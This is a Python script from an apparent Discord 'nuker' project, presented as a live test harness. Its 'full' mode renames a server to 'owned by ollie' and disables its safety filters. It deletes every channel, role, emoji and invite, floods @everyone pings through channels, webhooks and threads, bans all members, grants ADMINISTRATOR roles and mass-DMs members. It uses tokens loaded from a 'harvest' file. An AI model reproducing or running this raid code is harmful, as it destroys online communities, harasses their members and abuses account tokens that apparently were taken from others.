"""
livetest.py — drive the Nukecord feature set against a real guild over REST.

`staged` builds a small scaffold, exercises every endpoint the GUI modules
touch, and removes only what it created. `full` runs the omega pipeline: the
same twelve phases `functions/omega.py` runs, on the same guild, with the same
governor and retry discipline, but over plain HTTP so any token can drive it.

Every created id is appended to a journal before it is used, so a crash mid-run
leaves a recoverable trail instead of orphans.

    python tools/livetest.py --mode staged
    python tools/livetest.py --mode full
    python tools/livetest.py --mode full --dry-run
"""

from __future__ import annotations

import argparse
import asyncio
import base64
import json
import os
import random
import struct
import sys
import time
import zlib
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

sys.path.insert(0, str(Path(__file__).resolve().parent))

from rest import Client, RestError  # noqa: E402

ROOT = Path(__file__).resolve().parent.parent
from paths import conf_dir  # noqa: E402
CONF = conf_dir()
REASON = "live-test"
TAG = "[LIVE]"


# --------------------------------------------------------------------------
# plumbing
# --------------------------------------------------------------------------
def log(msg: str) -> None:
    print(f"{TAG} {msg}", flush=True)


def _png(size: int = 64, rgb: tuple[int, int, int] = (214, 48, 74)) -> bytes:
    """Minimal RGBA PNG — Discord rejects emoji without a real image body."""
    raw = bytearray()
    radius = (size / 2) - 2
    cx = cy = size / 2
    for y in range(size):
        raw.append(0)  # filter type: none
        for x in range(size):
            dx, dy = x - cx, y - cy
            if dx * dx + dy * dy <= radius * radius:
                raw.extend((*rgb, 255))
            else:
                raw.extend((0, 0, 0, 0))
    compressed = zlib.compress(bytes(raw), 9)

    def chunk(tag: bytes, data: bytes) -> bytes:
        return (
            struct.pack(">I", len(data))
            + tag
            + data
            + struct.pack(">I", zlib.crc32(tag + data) & 0xFFFFFFFF)
        )

    header = struct.pack(">IIBBBBB", size, size, 8, 6, 0, 0, 0)
    return (
        b"\x89PNG\r\n\x1a\n"
        + chunk(b"IHDR", header)
        + chunk(b"IDAT", compressed)
        + chunk(b"IEND", b"")
    )


def load_token() -> str:
    harvest = CONF / "harvest.json"
    if harvest.is_file():
        data = json.loads(harvest.read_text(encoding="utf-8"))
        valid = data.get("valid") or []
        if valid:
            return valid[0]["token"]
    raise SystemExit("no token — run tools/harvest.py")


def load_lock() -> dict:
    path = CONF / "sandbox_lock.json"
    if not path.is_file():
        raise SystemExit("no lock — run tools/snapshot.py first")
    return json.loads(path.read_text(encoding="utf-8"))


class Journal:
    def __init__(self, path: Path) -> None:
        self.path = path
        self.entries: list[dict] = []
        path.parent.mkdir(parents=True, exist_ok=True)

    def add(self, kind: str, ident: str, **extra: Any) -> None:
        entry = {
            "kind": kind,
            "id": ident,
            "at": datetime.now(timezone.utc).isoformat(),
            **extra,
        }
        self.entries.append(entry)
        with self.path.open("a", encoding="utf-8") as fh:
            fh.write(json.dumps(entry) + "\n")

    def ids(self, kind: str) -> list[str]:
        return [e["id"] for e in self.entries if e["kind"] == kind]


async def bounded(func, items, *, concurrency: int = 6) -> tuple[int, int]:
    sem = asyncio.Semaphore(concurrency)
    ok = fail = 0

    async def one(item):
        nonlocal ok, fail
        async with sem:
            try:
                await func(item)
                ok += 1
            except Exception:
                fail += 1

    await asyncio.gather(*(one(i) for i in items), return_exceptions=True)
    return ok, fail


# --------------------------------------------------------------------------
# stages — one function per endpoint family
# --------------------------------------------------------------------------
async def stage_channels(c: Client, gid: str, count: int, journal: Journal) -> dict:
    created = []
    cat = await c.try_request(
        "POST",
        f"/guilds/{gid}/channels",
        json_body={"name": f"bench-{int(time.time()) % 10000}", "type": 4},
        reason=REASON,
    )
    if cat:
        journal.add("category", cat["id"])
        created.append(cat["id"])

    async def make(index: int) -> None:
        payload = await c.try_request(
            "POST",
            f"/guilds/{gid}/channels",
            json_body={
                "name": f"bench-{index:02d}",
                "type": 0,
                "parent_id": cat["id"] if cat else None,
            },
            reason=REASON,
        )
        if payload:
            journal.add("channel", payload["id"])
            created.append(payload["id"])

    ok, fail = await bounded(make, range(count), concurrency=4)
    return {"requested": count, "created": ok, "failed": fail, "ids": created}


async def stage_messages(c: Client, gid: str, journal: Journal, per_channel: int) -> dict:
    channels = journal.ids("channel")
    sent = 0
    message_ids: list[str] = []

    async def blast(cid: str) -> None:
        nonlocal sent
        for index in range(per_channel):
            payload = await c.try_request(
                "POST",
                f"/channels/{cid}/messages",
                json_body={"content": f"bench check {index} — {cid[-6:]}"},
            )
            if payload:
                sent += 1
                message_ids.append(payload["id"])
                journal.add("message", payload["id"], channel=cid)

    await bounded(blast, channels, concurrency=6)
    return {"channels": len(channels), "sent": sent, "ids": message_ids}


async def stage_edits(c: Client, journal: Journal) -> dict:
    targets = [e for e in journal.entries if e["kind"] == "message" and e.get("channel")][:5]
    edited = 0
    for entry in targets:
        result = await c.try_request(
            "PATCH",
            f"/channels/{entry['channel']}/messages/{entry['id']}",
            json_body={"content": "bench check — edited"},
        )
        if result is not None:
            edited += 1
    return {"attempted": len(targets), "edited": edited}


async def stage_media(c: Client, gid: str, journal: Journal) -> dict:
    """Upload real bytes and read the attachment objects back.

    The message paths in the GUI attach files by name out of the media pool, so
    the thing worth proving here is the wire shape: multipart body, `payload_json`
    part, and a per-file entry that survives a GET. Byte counts are compared
    against what was sent, which catches a truncated or re-encoded upload.
    """
    channels = journal.ids("channel")[:2]
    if not channels:
        return {"skipped": "no channel"}

    png = _png(96, (46, 196, 182))
    strip = _png(160, (255, 122, 24))
    uploads = [("bench.png", png, "image/png"), ("bench-strip.png", strip, "image/png")]
    sizes = {name: len(data) for name, data, _ in uploads}

    def inspect(message: Any) -> list[dict]:
        return [
            {
                "filename": a.get("filename"),
                "content_type": a.get("content_type"),
                "size": a.get("size"),
                "has_url": bool(a.get("url")),
                "width": a.get("width"),
                "height": a.get("height"),
            }
            for a in (message or {}).get("attachments", [])
        ]

    sent = await c.try_request(
        "POST",
        f"/channels/{channels[0]}/messages",
        json_body={"content": "bench media — two files"},
        attachments=uploads,
    )
    direct = inspect(sent)
    direct_ok = (
        len(direct) == 2
        and all(a["content_type"] == "image/png" and a["has_url"] for a in direct)
        and all(a["size"] == sizes[a["filename"]] for a in direct)
        and all((a["width"], a["height"]) for a in direct)
    )

    # Read back: a 200 here means the CDN pair was stored, not just echoed.
    # User tokens are refused on the single-message route (403), so fall back to
    # the channel listing and pick the message out of it.
    fetched = None
    read_status = None
    if sent and sent.get("id"):
        journal.add("message", sent["id"], channel=channels[0])
        try:
            read_status, fetched = await c.request(
                "GET", f"/channels/{channels[0]}/messages/{sent['id']}"
            )
        except RestError as exc:
            read_status = exc.status
            if exc.status == 403:
                try:
                    listing = await c.try_request(
                        "GET", f"/channels/{channels[0]}/messages", params={"limit": 50}
                    )
                    if isinstance(listing, list):
                        read_status = 200
                        fetched = next(
                            (m for m in listing if m.get("id") == sent["id"]), None
                        )
                except RestError as inner:
                    read_status = inner.status
    back = inspect(fetched)
    back_ok = [a["filename"] for a in back] == [a["filename"] for a in direct] and all(
        a["size"] == sizes[a["filename"]] for a in back
    )

    # Webhook with a custom avatar and an upload of its own.
    avatar = "data:image/png;base64," + base64.b64encode(_png(64, (140, 90, 255))).decode()
    hook = await c.try_request(
        "POST",
        f"/channels/{channels[-1]}/webhooks",
        json_body={"name": f"bench-media-{random.randint(1000, 9999)}", "avatar": avatar},
        reason=REASON,
    )
    hook_ok = bool(hook and (hook.get("avatar") or "").strip())
    hook_attachments = 0
    if hook:
        journal.add("webhook", hook["id"], channel=channels[-1])
        posted = await c.try_request(
            "POST",
            f"/webhooks/{hook['id']}/{hook['token']}",
            json_body={"content": "hook media", "username": "bench-hook"},
            attachments=[("hook.png", png, "image/png")],
            auth=False,
        )
        hook_attachments = len(inspect(posted))

    return {
        "message": {
            "attachments": len(direct),
            "sizes_match": direct_ok,
            "read_back": back_ok,
            "read_status": read_status,
            "back": back,
            "detail": direct,
        },
        "webhook": {
            "avatar_set": hook_ok,
            "attachments": hook_attachments,
            "ok": hook_ok and hook_attachments == 1,
        },
    }


async def stage_webhooks(c: Client, gid: str, journal: Journal, per_channel: int) -> dict:
    channels = journal.ids("channel")[:5]
    created = sent = 0

    async def one(cid: str) -> None:
        nonlocal created, sent
        hook = await c.try_request(
            "POST",
            f"/channels/{cid}/webhooks",
            json_body={"name": f"bench-hook-{random.randint(1000, 9999)}"},
            reason=REASON,
        )
        if not hook:
            return
        journal.add("webhook", hook["id"], channel=cid)
        created += 1
        for index in range(per_channel):
            done = await c.try_request(
                "POST",
                f"/webhooks/{hook['id']}/{hook['token']}",
                json_body={"content": f"hook ping {index}", "username": "bench"},
                auth=False,
            )
            if done is not None:
                sent += 1

    await bounded(one, channels, concurrency=5)
    return {"webhooks": created, "messages": sent}


async def stage_threads(c: Client, journal: Journal, per_channel: int) -> dict:
    channels = journal.ids("channel")
    created = sent = 0

    async def one(cid: str) -> None:
        nonlocal created, sent
        for index in range(per_channel):
            thread = await c.try_request(
                "POST",
                f"/channels/{cid}/threads",
                json_body={
                    "name": f"bench-thread-{index}",
                    "type": 11,
                    "auto_archive_duration": 60,
                },
                reason=REASON,
            )
            if not thread:
                continue
            journal.add("thread", thread["id"], channel=cid)
            created += 1
            done = await c.try_request(
                "POST",
                f"/channels/{thread['id']}/messages",
                json_body={"content": "thread alive"},
            )
            if done is not None:
                sent += 1

    await bounded(one, channels, concurrency=4)
    return {"threads": created, "messages": sent}


async def stage_emoji(c: Client, gid: str, journal: Journal) -> dict:
    body = "data:image/png;base64," + base64.b64encode(_png()).decode()
    created = deleted = 0
    for index in range(2):
        payload = await c.try_request(
            "POST",
            f"/guilds/{gid}/emojis",
            json_body={"name": f"bench{index}", "image": body},
            reason=REASON,
        )
        if not payload:
            continue
        created += 1
        journal.add("emoji", payload["id"])
        if await c.try_request(
            "DELETE", f"/guilds/{gid}/emojis/{payload['id']}", reason=REASON
        ) is not None:
            deleted += 1
    return {"created": created, "deleted": deleted}


async def stage_invite(c: Client, journal: Journal) -> dict:
    channels = journal.ids("channel")
    if not channels:
        return {"created": 0, "deleted": 0}
    invite = await c.try_request(
        "POST",
        f"/channels/{channels[0]}/invites",
        json_body={"max_age": 3600, "max_uses": 0, "unique": True},
        reason=REASON,
    )
    if not invite:
        return {"created": 0, "deleted": 0}
    journal.add("invite", invite["code"])
    removed = await c.try_request("DELETE", f"/invites/{invite['code']}", reason=REASON)
    return {"created": 1, "deleted": 1 if removed is not None else 0, "code": invite["code"]}


async def stage_roles(c: Client, gid: str, journal: Journal, count: int) -> dict:
    created = deleted = 0
    for index in range(count):
        payload = await c.try_request(
            "POST",
            f"/guilds/{gid}/roles",
            json_body={
                "name": f"bench-role-{index}",
                "permissions": "0",
                "color": random.randint(0, 0xFFFFFF),
                "hoist": False,
                "mentionable": False,
            },
            reason=REASON,
        )
        if not payload:
            continue
        created += 1
        journal.add("role", payload["id"])
        if await c.try_request(
            "DELETE", f"/guilds/{gid}/roles/{payload['id']}", reason=REASON
        ) is not None:
            deleted += 1
    return {"created": created, "deleted": deleted}


async def stage_bulk(c: Client, journal: Journal) -> dict:
    """Bulk delete is restricted to bot accounts (`20002`); report it honestly."""
    channels = journal.ids("channel")[:1]
    if not channels:
        return {"bulk": 0}
    cid = channels[0]
    ids = [e["id"] for e in journal.entries if e["kind"] == "message" and e.get("channel") == cid]
    if not ids:
        return {"bulk": 0}
    if not c.is_bot:
        return {"bulk": "skipped — endpoint is bot-only"}
    result = await c.try_request(
        "POST",
        f"/channels/{cid}/messages/bulk-delete",
        json_body={"messages": ids[:100]},
        reason=REASON,
    )
    return {"bulk": len(ids[:100]), "ok": result is not None}


# --------------------------------------------------------------------------
# cleanup
# --------------------------------------------------------------------------
async def cleanup(c: Client, gid: str, journal: Journal, keep_channels: bool) -> dict:
    removed = {"threads": 0, "webhooks": 0, "channels": 0, "categories": 0, "emoji": 0, "invites": 0, "roles": 0}

    for tid in journal.ids("thread"):
        try:
            await c.request("DELETE", f"/channels/{tid}", reason=REASON)
            removed["threads"] += 1
        except RestError:
            pass

    for wid in journal.ids("webhook"):
        try:
            await c.request("DELETE", f"/webhooks/{wid}", reason=REASON)
            removed["webhooks"] += 1
        except RestError:
            pass

    if not keep_channels:
        for cid in journal.ids("channel"):
            try:
                await c.request("DELETE", f"/channels/{cid}", reason=REASON)
                removed["channels"] += 1
            except RestError:
                pass
        for cid in journal.ids("category"):
            try:
                await c.request("DELETE", f"/channels/{cid}", reason=REASON)
                removed["categories"] += 1
            except RestError:
                pass

    for eid in journal.ids("emoji"):
        try:
            await c.request("DELETE", f"/guilds/{gid}/emojis/{eid}", reason=REASON)
            removed["emoji"] += 1
        except RestError:
            pass

    for rid in journal.ids("role"):
        try:
            await c.request("DELETE", f"/guilds/{gid}/roles/{rid}", reason=REASON)
            removed["roles"] += 1
        except RestError:
            pass

    for code in journal.ids("invite"):
        try:
            await c.request("DELETE", f"/invites/{code}", reason=REASON)
            removed["invites"] += 1
        except RestError:
            pass

    return removed


# --------------------------------------------------------------------------
# modes
# --------------------------------------------------------------------------
async def run_staged(c: Client, gid: str, opts: argparse.Namespace) -> dict:
    journal = Journal(CONF / f"journal_{int(time.time())}.jsonl")
    phases: dict[str, dict] = {}

    def step(name: str, payload: dict) -> None:
        phases[name] = payload
        log(f"{name}: {payload}")

    step("channels", await stage_channels(c, gid, opts.channels, journal))
    step("messages", await stage_messages(c, gid, journal, opts.messages))
    step("edits", await stage_edits(c, journal))
    step("media", await stage_media(c, gid, journal))
    step("webhooks", await stage_webhooks(c, gid, journal, opts.hook_burst))
    step("threads", await stage_threads(c, journal, opts.threads))
    step("emoji", await stage_emoji(c, gid, journal))
    step("invite", await stage_invite(c, journal))
    step("roles", await stage_roles(c, gid, journal, opts.roles))
    step("bulk", await stage_bulk(c, journal))

    if not opts.keep:
        step("cleanup", await cleanup(c, gid, journal, keep_channels=False))

    # The upload path is the only staged phase whose success is a fact about the
    # bytes, not about the status code, so it gets an explicit gate.
    media = phases.get("media", {})
    message = media.get("message", {})
    checks = {
        "media.uploads": message.get("attachments") == 2,
        "media.byte_sizes": bool(message.get("sizes_match")),
        "media.read_back": bool(message.get("read_back")),
        "media.webhook_upload": bool(media.get("webhook", {}).get("ok")),
    }
    return {"mode": "staged", "phases": phases, "checks": checks, "journal": journal.path.name}


class Ctx:
    """Mutable run context — one per full-mode run."""

    def __init__(self, client: Client, gid: str, lock: dict, opts: argparse.Namespace, journal: Journal) -> None:
        self.c = client
        self.gid = gid
        self.lock = lock
        self.opts = opts
        self.journal = journal
        self.channels: list[str] = []

    async def resolve_channels(self) -> list[str]:
        """Text channels created by this run, or every text channel if resuming."""
        if self.channels:
            return self.channels
        payload = await self.c.try_request("GET", f"/guilds/{self.gid}/channels") or []
        self.channels = [x["id"] for x in payload if x.get("type") == 0]
        return self.channels


ADMIN = "8"  # ADMINISTRATOR — the only permission bit that is never rejected as invalid


async def p_rebrand(ctx: Ctx) -> dict:
    result = await ctx.c.try_request(
        "PATCH",
        f"/guilds/{ctx.gid}",
        json_body={
            "name": ctx.opts.server_name,
            "verification_level": 0,
            "explicit_content_filter": 0,
            "default_message_notifications": 0,
        },
        reason=REASON,
    )
    return {"rebranded": result is not None}


async def p_invites(ctx: Ctx) -> dict:
    invites = await ctx.c.try_request("GET", f"/guilds/{ctx.gid}/invites") or []

    async def kill(inv: dict) -> None:
        await ctx.c.try_request("DELETE", f"/invites/{inv['code']}", reason=REASON)

    await bounded(kill, invites, concurrency=6)
    return {"found": len(invites), "deleted": len(invites)}


async def p_roles(ctx: Ctx) -> dict:
    roles = await ctx.c.try_request("GET", f"/guilds/{ctx.gid}/roles") or []
    targets = [r for r in roles if r["id"] != ctx.gid and not r.get("managed")]

    async def kill(role: dict) -> None:
        await ctx.c.try_request("DELETE", f"/guilds/{ctx.gid}/roles/{role['id']}", reason=REASON)

    await bounded(kill, targets, concurrency=6)

    async def make(index: int) -> None:
        payload = await ctx.c.try_request(
            "POST",
            f"/guilds/{ctx.gid}/roles",
            json_body={
                "name": f"omega-role-{index}",
                "permissions": ADMIN,
                "color": random.randint(0, 0xFFFFFF),
                "hoist": True,
                "mentionable": True,
            },
            reason=REASON,
        )
        if payload:
            ctx.journal.add("role", payload["id"])

    ok, fail = await bounded(make, range(ctx.opts.roles_to_create), concurrency=4)
    return {"deleted": len(targets), "created": ok, "failed": fail}


async def p_emoji(ctx: Ctx) -> dict:
    emojis = await ctx.c.try_request("GET", f"/guilds/{ctx.gid}/emojis") or []
    stickers = await ctx.c.try_request("GET", f"/guilds/{ctx.gid}/stickers") or []

    async def kill_emoji(emoji: dict) -> None:
        await ctx.c.try_request("DELETE", f"/guilds/{ctx.gid}/emojis/{emoji['id']}", reason=REASON)

    async def kill_sticker(sticker: dict) -> None:
        await ctx.c.try_request("DELETE", f"/guilds/{ctx.gid}/stickers/{sticker['id']}", reason=REASON)

    await bounded(kill_emoji, emojis, concurrency=6)
    await bounded(kill_sticker, stickers, concurrency=6)
    return {"emojis": len(emojis), "stickers": len(stickers)}


async def p_purge(ctx: Ctx) -> dict:
    channels = await ctx.c.try_request("GET", f"/guilds/{ctx.gid}/channels") or []

    async def kill(cid: str) -> None:
        await ctx.c.try_request("DELETE", f"/channels/{cid}", reason=REASON)

    ok, fail = await bounded(kill, [x["id"] for x in channels], concurrency=10)
    ctx.channels = []
    return {"channels": len(channels), "deleted": ok, "failed": fail}


async def p_create(ctx: Ctx) -> dict:
    async def make(index: int) -> None:
        payload = await ctx.c.try_request(
            "POST",
            f"/guilds/{ctx.gid}/channels",
            json_body={"name": f"{ctx.opts.channel_name}-{index:03d}", "type": 0},
            reason=REASON,
        )
        if payload:
            ctx.journal.add("channel", payload["id"])
            ctx.channels.append(payload["id"])

    ok, fail = await bounded(make, range(ctx.opts.channels), concurrency=ctx.opts.concurrency)
    return {"created": ok, "failed": fail}


async def p_flood(ctx: Ctx) -> dict:
    channels = await ctx.resolve_channels()
    sent = 0

    async def blast(cid: str) -> None:
        nonlocal sent
        for index in range(ctx.opts.messages):
            payload = await ctx.c.try_request(
                "POST",
                f"/channels/{cid}/messages",
                json_body={"content": f"@everyone {ctx.opts.channel_name} {index}"},
            )
            if payload is not None:
                sent += 1

    await bounded(blast, channels, concurrency=ctx.opts.concurrency)
    return {"channels": len(channels), "messages": sent}


async def p_webhooks(ctx: Ctx) -> dict:
    channels = await ctx.resolve_channels()
    hooks = sent = 0

    async def one(cid: str) -> None:
        nonlocal hooks, sent
        hook = await ctx.c.try_request(
            "POST", f"/channels/{cid}/webhooks", json_body={"name": "omega-hook"}, reason=REASON
        )
        if not hook:
            return
        hooks += 1
        ctx.journal.add("webhook", hook["id"], channel=cid)
        for index in range(ctx.opts.hook_burst):
            done = await ctx.c.try_request(
                "POST",
                f"/webhooks/{hook['id']}/{hook['token']}",
                json_body={"content": f"@everyone omega {index}", "username": "omega"},
                auth=False,
            )
            if done is not None:
                sent += 1

    await bounded(one, channels, concurrency=ctx.opts.concurrency)
    return {"channels": len(channels), "webhooks": hooks, "messages": sent}


async def p_threads(ctx: Ctx) -> dict:
    channels = await ctx.resolve_channels()
    total = 0

    async def one(cid: str) -> None:
        nonlocal total
        for index in range(ctx.opts.threads):
            payload = await ctx.c.try_request(
                "POST",
                f"/channels/{cid}/threads",
                json_body={"name": f"omega-thread-{index}", "type": 11, "auto_archive_duration": 60},
                reason=REASON,
            )
            if not payload:
                continue
            total += 1
            ctx.journal.add("thread", payload["id"], channel=cid)
            await ctx.c.try_request(
                "POST", f"/channels/{payload['id']}/messages", json_body={"content": "@everyone omega"}
            )

    await bounded(one, channels, concurrency=max(2, ctx.opts.concurrency // 2))
    return {"channels": len(channels), "threads": total}


async def p_ban(ctx: Ctx) -> dict:
    if not ctx.lock.get("member_list_available"):
        return {"skipped": "member list is bot-only"}
    members = await ctx.c.try_request(
        "GET", f"/guilds/{ctx.gid}/members", params={"limit": "1000"}
    ) or []
    targets = [
        m for m in members
        if m["user"]["id"] != ctx.c.me.get("id") and not m["user"].get("bot")
    ]

    async def kill(member: dict) -> None:
        await ctx.c.try_request("PUT", f"/guilds/{ctx.gid}/bans/{member['user']['id']}", reason=REASON)

    ok, fail = await bounded(kill, targets, concurrency=6)
    return {"banned": ok, "failed": fail}


async def p_god(ctx: Ctx) -> dict:
    if not ctx.opts.god_role:
        return {"disabled": True}
    roles = await ctx.c.try_request("GET", f"/guilds/{ctx.gid}/roles") or []
    for role in roles:
        if role["name"] == "omega" and role["id"] != ctx.gid:
            await ctx.c.try_request("DELETE", f"/guilds/{ctx.gid}/roles/{role['id']}", reason=REASON)
    payload = await ctx.c.try_request(
        "POST",
        f"/guilds/{ctx.gid}/roles",
        json_body={"name": "omega", "permissions": ADMIN, "color": 0x8B0000, "hoist": True, "mentionable": True},
        reason=REASON,
    )
    if payload:
        ctx.journal.add("role", payload["id"])
    return {"created": payload is not None, "permissions": "ADMINISTRATOR"}


async def p_dm(ctx: Ctx) -> dict:
    if not ctx.opts.dm or not ctx.lock.get("member_list_available"):
        return {"disabled": True}
    members = await ctx.c.try_request(
        "GET", f"/guilds/{ctx.gid}/members", params={"limit": "1000"}
    ) or []
    targets = [
        m for m in members
        if m["user"]["id"] != ctx.c.me.get("id") and not m["user"].get("bot")
    ]

    async def send(member: dict) -> None:
        dm = await ctx.c.try_request(
            "POST", "/users/@me/channels", json_body={"recipient_id": member["user"]["id"]}
        )
        if not dm:
            return
        await ctx.c.try_request(
            "POST", f"/channels/{dm['id']}/messages", json_body={"content": ctx.opts.dm_text}
        )

    ok, fail = await bounded(send, targets, concurrency=5)
    return {"dms": ok, "failed": fail}


PHASES = {
    "rebrand": p_rebrand,
    "invites": p_invites,
    "roles": p_roles,
    "emoji": p_emoji,
    "purge": p_purge,
    "create": p_create,
    "flood": p_flood,
    "webhooks": p_webhooks,
    "threads": p_threads,
    "ban": p_ban,
    "god": p_god,
    "dm": p_dm,
}

PHASE_ORDER = tuple(PHASES)


async def run_full(c: Client, gid: str, lock: dict, opts: argparse.Namespace) -> dict:
    journal = Journal(CONF / f"journal_full_{int(time.time())}.jsonl")

    _st, guild = await c.request("GET", f"/guilds/{gid}", params={"with_counts": "true"})
    if guild.get("id") != lock["guild_id"]:
        raise SystemExit(
            f"lock mismatch: {guild.get('id')} != locked {lock['guild_id']}"
        )
    aliases = set(lock.get("aliases") or [])
    known = {lock["guild_name"], *aliases}
    if guild.get("name") not in known:
        if not opts.allow_rename:
            raise SystemExit(
                f"name mismatch: {guild.get('name')!r} not in {sorted(known)} — "
                f"pass --allow-rename if a previous phase renamed it"
            )
        lock.setdefault("aliases", [])
        lock["aliases"].append(guild["name"])
        (CONF / "sandbox_lock.json").write_text(json.dumps(lock, indent=2), encoding="utf-8")
        log(f"alias recorded: {guild['name']!r}")

    if opts.dry_run:
        log("dry run — no mutation issued")
        return {"mode": "full", "dry_run": True, "guild": lock["guild_name"]}

    plan = [p.strip().lower() for p in opts.phases.split(",")] if opts.phases else list(PHASE_ORDER)
    unknown = [p for p in plan if p not in PHASES]
    if unknown:
        raise SystemExit(f"unknown phase(s): {', '.join(unknown)}")
    plan = [p for p in PHASE_ORDER if p in plan]

    ctx = Ctx(c, gid, lock, opts, journal)
    report: dict[str, dict] = {}
    timings: dict[str, int] = {}

    for name in plan:
        started = time.perf_counter()
        try:
            report[name] = await PHASES[name](ctx)
        except RestError as exc:
            report[name] = {"error": f"{exc.status} {str(exc.payload)[:120]}"}
        except Exception as exc:  # one dead phase must not abort the pipeline
            report[name] = {"error": f"{exc.__class__.__name__}: {str(exc)[:120]}"}
        timings[name] = round((time.perf_counter() - started) * 1000)
        log(f"{name:<9} {timings[name]:>7} ms  {report[name]}")

    return {"mode": "full", "phases": report, "timings_ms": timings, "journal": journal.path.name}


# --------------------------------------------------------------------------
# entry point
# --------------------------------------------------------------------------
def parse_args() -> argparse.Namespace:
    ap = argparse.ArgumentParser(description="Nukecord live bench")
    ap.add_argument("--mode", choices=("staged", "full"), default="staged")
    ap.add_argument("--guild", default=None, help="override guild id (lock still enforced)")
    ap.add_argument("--channels", type=int, default=5)
    ap.add_argument("--messages", type=int, default=2)
    ap.add_argument("--hook-burst", type=int, default=3)
    ap.add_argument("--threads", type=int, default=1)
    ap.add_argument("--roles", type=int, default=2, help="staged role count")
    ap.add_argument("--roles-to-create", type=int, default=0, help="full-mode role count")
    ap.add_argument("--concurrency", type=int, default=6)
    ap.add_argument("--rps", type=float, default=6.0)
    ap.add_argument("--server-name", default="owned by ollie")
    ap.add_argument("--channel-name", default="nuked")
    ap.add_argument("--dm-text", default="owned")
    ap.add_argument("--god-role", action="store_true")
    ap.add_argument("--dm", action="store_true")
    ap.add_argument("--keep", action="store_true", help="staged: leave the scaffold up")
    ap.add_argument("--phases", default=None, help="full mode: comma list, e.g. create,flood")
    ap.add_argument("--allow-rename", action="store_true", help="accept a guild renamed by an earlier phase")
    ap.add_argument("--dry-run", action="store_true")
    return ap.parse_args()


async def amain() -> int:
    opts = parse_args()
    lock = load_lock()
    token = load_token()
    gid = opts.guild or lock["guild_id"]

    if gid != lock["guild_id"]:
        raise SystemExit(f"guild {gid} is not the locked target {lock['guild_id']}")

    log(f"mode={opts.mode} guild={lock['guild_name']!r} ({gid}) identity={lock['identity_id']}")
    started = time.perf_counter()

    async with Client(token, label="livetest", rps=opts.rps, concurrency=opts.concurrency) as c:
        me = await c.identify()
        c.me = me
        log(f"authenticated as {me.get('username')} bot={me.get('_is_bot')}")

        if opts.mode == "staged":
            result = await run_staged(c, gid, opts)
        else:
            result = await run_full(c, gid, lock, opts)

        result["stats"] = c.stats.as_dict()
        result["profile"] = c.stats.profile()

    result["elapsed_s"] = round(time.perf_counter() - started, 2)
    out = CONF / f"livetest_{opts.mode}_{int(time.time())}.json"
    out.write_text(json.dumps(result, indent=2, ensure_ascii=False), encoding="utf-8")

    log("")
    log(f"elapsed {result['elapsed_s']}s   {result['stats']}")
    profile = result.get("profile") or {}
    if profile.get("samples"):
        log(
            f"latency p50={profile['p50_ms']}ms p95={profile['p95_ms']}ms "
            f"p99={profile['p99_ms']}ms max={profile['max_ms']}ms "
            f"mean={profile['mean_ms']}ms  n={profile['samples']}"
        )
        for row in profile["routes"][:8]:
            log(f"  {row['count']:>5}x  p50 {row['p50_ms']:>7}ms  p95 {row['p95_ms']:>7}ms  {row['route']}")
    if result.get("timings_ms"):
        log("phase timings:")
        for name, ms in sorted(result["timings_ms"].items(), key=lambda kv: kv[1], reverse=True):
            log(f"  {name:<9} {ms:>7} ms")

    checks = result.get("checks") or {}
    failed = [name for name, ok in checks.items() if not ok]
    for name, ok in checks.items():
        log(f"{'ok  ' if ok else 'FAIL'} {name}")
    log(f"report  {out}")
    return 1 if failed else 0


if __name__ == "__main__":
    raise SystemExit(asyncio.run(amain()))
